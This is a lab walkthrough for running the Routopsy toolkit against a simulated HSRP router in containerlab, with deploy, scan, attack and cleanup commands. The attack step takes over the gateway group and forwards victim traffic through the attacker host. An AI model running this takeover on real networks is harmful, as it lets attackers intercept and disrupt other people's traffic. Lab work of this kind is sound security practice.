# HSRP gateway-takeover walkthrough

> **The "victim router" here is simulated.** HSRP is Cisco-proprietary and there
> is **no open-source HSRP daemon** — FRR doesn't implement it and keepalived is
> VRRP-only. So this lab's active router is a small **scapy speaker**
> ([`hsrp_speaker.py`](hsrp_speaker.py)) that emits HSRPv1 active-router hellos.
> It's enough to exercise Routopsy's HSRP **scan** and attack, but it is a
> crafted speaker, not a real routing device, and it won't actually reroute the
> victim's traffic the way a real gateway would.

The speaker is the Active router for HSRP group 1, VIP `10.71.71.100`, priority
100, cleartext auth — the condition Routopsy flags (`state=Active`,
`priority < 255`, cleartext).

## Deploy

```bash
cd playground/containerlab/hsrp
./deploy.sh
```

The speaker node installs `iproute2` + `scapy` at start, so give it ~40–60s,
then confirm the hellos:

```bash
sudo tcpdump -ni clabhsrp udp port 1985 -c 2
#   10.71.71.2.1985 > 224.0.0.2.1985: HSRPv0-hello ... state=active group=1 addr=10.71.71.100
```

## Scan

```bash
cd ../../../routopsy-toolkit
sudo .venv/bin/python main.py --interface clabhsrp --protocol hsrp --scan --count 3
#   [+]Detected a vulnerable HSRP configuration for 10.71.71.2
```

## Attack — take over the group

```bash
sudo .venv/bin/python main.py --interface clabhsrp --protocol hsrp \
     --attack --target 10.71.71.2 --attack-count 15 --count 3
```

Routopsy sends higher-priority HSRP to become the Active router for the group,
enabling IP forwarding so the victim's gateway traffic transits it.
`--attack-count` is how many HSRP packets to send before it cleans up.

> ⚠️ **Run this from a host you have out-of-band/console access to.** The HSRP
> attack performs a gateway takeover that enables IP forwarding and manipulates
> the attacker host's routing. If it is interrupted before its cleanup runs, it
> can leave the host's networking in a broken state (we knocked a lab VM off the
> network this way) — recover with `--clean`, or reboot if you can't. Don't run
> it on a box you can only reach over the network path it's attacking, and give
> it enough memory headroom.

## Clean up

```bash
sudo .venv/bin/python main.py --interface clabhsrp --protocol hsrp --clean --target 10.71.71.2
cd ../playground/containerlab/hsrp && ./destroy.sh
```
